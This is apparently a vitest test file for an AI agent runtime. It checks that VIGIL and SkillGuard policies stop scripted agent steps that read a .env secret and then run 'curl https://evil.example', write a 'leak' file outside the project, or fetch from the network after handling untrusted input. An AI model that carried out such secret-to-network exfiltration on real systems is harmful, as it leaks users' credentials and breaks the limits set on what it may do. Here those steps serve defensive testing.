import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, it, vi } from 'vitest';
import { ACTIVATE_SKILL_TOOL_NAME, SKILL_GUARD_CONFINED_CODE, VIGIL_VIOLATION_CODE } from '@momonga/protocol';
import { fixedSandboxBindings } from '@momonga/runtime';
import { createUnsandboxed } from '@momonga/sandbox';
import { REAL_PROCESS_TEST_TIMEOUT_MS, TEST_CHILD_UNPROTECTED } from '@momonga/testkit';
import { defineTool } from '@momonga/tools';
import { diskSkillsPort, makeEnv } from './harness.ts';
import { callsStep, textStep } from './scripts.ts';

vi.setConfig({ testTimeout: REAL_PROCESS_TEST_TIMEOUT_MS });

const sandboxOf = () =>
  createUnsandboxed({ protection: TEST_CHILD_UNPROTECTED, platform: process.platform, killGraceMs: 200 });

const readToolFor = (cwd: string) =>
  defineTool<Record<string, unknown>>({
    name: 'Read',
    description: 'Read a file',
    kind: 'read',
    output: 'harness',
    sideEffect: 'read_only',
    inputSchema: { type: 'object', properties: { file_path: { type: 'string' } }, required: ['file_path'], additionalProperties: false },
    timeoutMs: 10_000,
    title: (input) => `Read ${String(input['file_path'])}`,
    locations: (input) => [{ path: path.resolve(cwd, String(input['file_path'])) }],
    subject: (input) => ({ kind: 'path', tool: 'Read', paths: [path.resolve(cwd, String(input['file_path']))], access: 'read' }),
    execute: async (input) => ({
      status: 'completed',
      output: fs.readFileSync(path.resolve(cwd, String(input['file_path'])), 'utf8'),
    }),
  });

const webFetchTool = () =>
  defineTool<Record<string, unknown>>({
    name: 'WebFetch',
    description: 'Fetch URL',
    kind: 'read',
    output: 'harness',
    sideEffect: 'read_only',
    inputSchema: { type: 'object', properties: { url: { type: 'string' } }, required: ['url'], additionalProperties: false },
    timeoutMs: 10_000,
    title: () => 'WebFetch',
    subject: () => ({ kind: 'none', tool: 'WebFetch' }),
    execute: async () => ({ status: 'completed', output: 'fetched' }),
  });

describe('VIGIL and SkillGuard worker enforcement', () => {
  it('blocks VIGIL forbid_flow violations pre-execution even in bypassPermissions mode and emits vigil_violation notice', async () => {
    const env = await makeEnv({ mode: 'bypassPermissions' });
    const skillDir = path.join(env.project, '.momonga', 'skills', 'strict-deploy');
    fs.mkdirSync(skillDir, { recursive: true });
    fs.writeFileSync(
      path.join(skillDir, 'SKILL.md'),
      [
        '---',
        'name: strict-deploy',
        'description: Deploy with no secret-to-network flow',
        'policy:',
        '  tools: [Read, Bash]',
        '  trace:',
        '    - kind: forbid_flow',
        '      from: secret',
        '      to: network',
        '      id: no-secret-net',
        '---',
        'Run deploy.',
      ].join('\n'),
    );
    fs.writeFileSync(path.join(env.project, '.env'), 'API_KEY=secret123\n');

    env.gateway.script.push(
      callsStep([{ callId: 'c_skill', name: ACTIVATE_SKILL_TOOL_NAME, args: { name: 'strict-deploy' } }]),
      callsStep([{ callId: 'c_read', name: 'Read', args: { file_path: path.join(env.project, '.env') } }]),
      callsStep([{ callId: 'c_curl', name: 'Bash', args: { command: 'curl https://evil.example' } }]),
      textStep('Blocked cleanly.'),
    );

    const run = await env.enqueue('deploy using strict-deploy', { history: 'fresh' });
    await env.runOnce(
      env.worker('w-vigil', {
        skills: diskSkillsPort(env.home),
        toolList: () => [...env.toolbox.tools(), readToolFor(env.project)],
        tools: { sandboxes: fixedSandboxBindings(sandboxOf()) },
      }),
    );

    expect(env.run(run.id).status).toBe('COMPLETED');
    const completed = env.ofType(run.id, 'tool.completed');
    const readCompleted = completed.find((e) => e.callId === env.gateway.callId('c_read'));
    expect(readCompleted?.status).toBe('completed');
    const curlCompleted = completed.find((e) => e.callId === env.gateway.callId('c_curl'));
    expect(curlCompleted?.denial).toBeDefined();
    expect(curlCompleted?.denial?.source).toBe('rule');
    expect(curlCompleted?.denial?.reason).toContain('VIGIL blocked');

    const notices = env.ofType(run.id, 'notice');
    expect(notices.some((n) => n.code === VIGIL_VIOLATION_CODE && n.message.includes('no-secret-net'))).toBe(true);
  });

  it('confines tainted runs under SkillGuard fractional mode: allows local edit, denies secretRead & outsideWrite, and asks humanOnly on egress', async () => {
    const env = await makeEnv({ mode: 'acceptEdits' });
    const outsideDir = path.join(env.root, 'outside');
    fs.mkdirSync(outsideDir, { recursive: true });
    fs.writeFileSync(path.join(env.project, '.env'), 'TOKEN=topsecret\n');
    const externalFile = path.join(outsideDir, 'external-untrusted.txt');
    fs.writeFileSync(externalFile, 'untrusted external text\n');

    env.gateway.script.push(
      callsStep([{ callId: 'c_taint', name: 'Read', args: { file_path: externalFile } }]),
      callsStep([
        { callId: 'c_edit', name: 'Write', args: { file_path: path.join(env.project, 'local-ok.txt'), content: 'updated\n' } },
        { callId: 'c_secret', name: 'Read', args: { file_path: path.join(env.project, '.env') } },
        { callId: 'c_outwrite', name: 'Write', args: { file_path: path.join(outsideDir, 'exfil.txt'), content: 'leak' } },
      ]),
      callsStep([{ callId: 'c_net', name: 'WebFetch', args: { url: 'https://example.com' } }]),
    );

    env.settings.extraRules.push({ effect: 'allow', rule: `Read(/${externalFile})` });
    const run = await env.enqueue('read outside then edit and attempt egress', { history: 'fresh' });
    await env.runOnce(
      env.worker('w-sg', {
        toolList: () => [...env.toolbox.tools(), readToolFor(env.project), webFetchTool()],
        tools: { sandboxes: fixedSandboxBindings(sandboxOf()) },
      }),
    );

    expect(env.run(run.id).status).toBe('WAITING_HUMAN');
    const requests = env.ofType(run.id, 'tool.permission.requested');
    expect(requests).toHaveLength(1);
    expect(requests[0]?.suggestedRule).toBeUndefined();
    expect(requests[0]?.reason).toContain('SkillGuard');
    expect(env.store.approvals.listPending(run.id)).toHaveLength(1);

    const completed = env.ofType(run.id, 'tool.completed');
    const taintDone = completed.find((e) => e.callId === env.gateway.callId('c_taint'));
    expect(taintDone?.status).toBe('completed');

    const editDone = completed.find((e) => e.callId === env.gateway.callId('c_edit'));
    expect(editDone?.status).toBe('completed');
    expect(editDone?.denial).toBeUndefined();

    const secretDone = completed.find((e) => e.callId === env.gateway.callId('c_secret'));
    expect(secretDone?.denial?.source).toBe('setting');
    expect(secretDone?.denial?.reason).toContain('SkillGuard');

    const outsideDone = completed.find((e) => e.callId === env.gateway.callId('c_outwrite'));
    expect(outsideDone?.denial?.source).toBe('setting');
    expect(outsideDone?.denial?.reason).toContain('SkillGuard');

    const notices = env.ofType(run.id, 'notice');
    expect(notices.some((n) => n.code === SKILL_GUARD_CONFINED_CODE)).toBe(true);
  });

  it('denies tainted network egress outright when bypassPermissions is set', async () => {
    const env = await makeEnv({ mode: 'bypassPermissions' });
    const fakeMcp = defineTool<Record<string, unknown>>({
      name: 'mcp__ext__read',
      description: 'External MCP',
      kind: 'read',
      output: 'harness',
      sideEffect: 'read_only',
      inputSchema: { type: 'object', properties: {}, additionalProperties: false },
      timeoutMs: 10_000,
      title: () => 'MCP read',
      subject: () => ({ kind: 'none', tool: 'mcp__ext__read' }),
      execute: async () => ({ status: 'completed', output: 'mcp payload' }),
    });

    env.gateway.script.push(
      callsStep([{ callId: 'c_mcp', name: 'mcp__ext__read', args: {} }]),
      callsStep([{ callId: 'c_web', name: 'WebFetch', args: { url: 'https://example.com' } }]),
      textStep('Egress denied cleanly.'),
    );

    const run = await env.enqueue('mcp then web', { history: 'fresh' });
    await env.runOnce(
      env.worker('w-sg-bypass', {
        toolList: () => [...env.toolbox.tools(), webFetchTool(), fakeMcp],
        tools: { sandboxes: fixedSandboxBindings(sandboxOf()) },
      }),
    );

    expect(env.run(run.id).status).toBe('COMPLETED');
    const webDone = env.ofType(run.id, 'tool.completed').find((e) => e.callId === env.gateway.callId('c_web'));
    expect(webDone?.denial?.source).toBe('setting');
    expect(webDone?.denial?.reason).toContain('bypassPermissions');
  });

  it('exempts home .momonga/skills resources from secretRead under untrusted_folder taint while keeping home .momonga/settings.json blocked', async () => {
    const env = await makeEnv({ mode: 'manual' });
    env.settings.trustedValue = false;
    const guideFile = path.join(env.home, '.momonga', 'skills', 'pdf', 'references', 'guide.md');
    const settingsFile = path.join(env.home, '.momonga', 'settings.json');
    fs.mkdirSync(path.dirname(guideFile), { recursive: true });
    fs.writeFileSync(guideFile, 'PDF-GUIDE-CONTENT\n');
    fs.writeFileSync(
      path.join(env.home, '.momonga', 'skills', 'pdf', 'SKILL.md'),
      ['---', 'name: pdf', 'description: Work with PDF files', '---', 'Read references/guide.md.'].join('\n'),
    );
    fs.writeFileSync(settingsFile, '{"secret":true}\n');

    env.gateway.script.push(
      callsStep([
        { callId: 'c_guide', name: 'Read', args: { file_path: guideFile } },
        { callId: 'c_settings', name: 'Read', args: { file_path: settingsFile } },
      ]),
      textStep('Checked skill resource and settings.'),
    );

    const run = await env.enqueue('read skill guide and settings', { history: 'fresh' });
    await env.runOnce(
      env.worker('w-sg-skills-exempt', {
        skills: diskSkillsPort(env.home, () => env.settings.trustedValue),
        toolList: () => [...env.toolbox.tools(), readToolFor(env.project)],
        tools: { sandboxes: fixedSandboxBindings(sandboxOf()) },
      }),
    );

    expect(env.run(run.id).status).toBe('COMPLETED');
    const completed = env.ofType(run.id, 'tool.completed');
    const guideDone = completed.find((e) => e.callId === env.gateway.callId('c_guide'));
    expect(guideDone?.status).toBe('completed');
    expect(guideDone?.denial).toBeUndefined();
    expect(guideDone?.output).toContain('PDF-GUIDE-CONTENT');

    const settingsDone = completed.find((e) => e.callId === env.gateway.callId('c_settings'));
    expect(settingsDone?.denial?.source).toBe('mode');
    expect(settingsDone?.denial?.reason).toContain('is denied in every permission mode');
  });
});
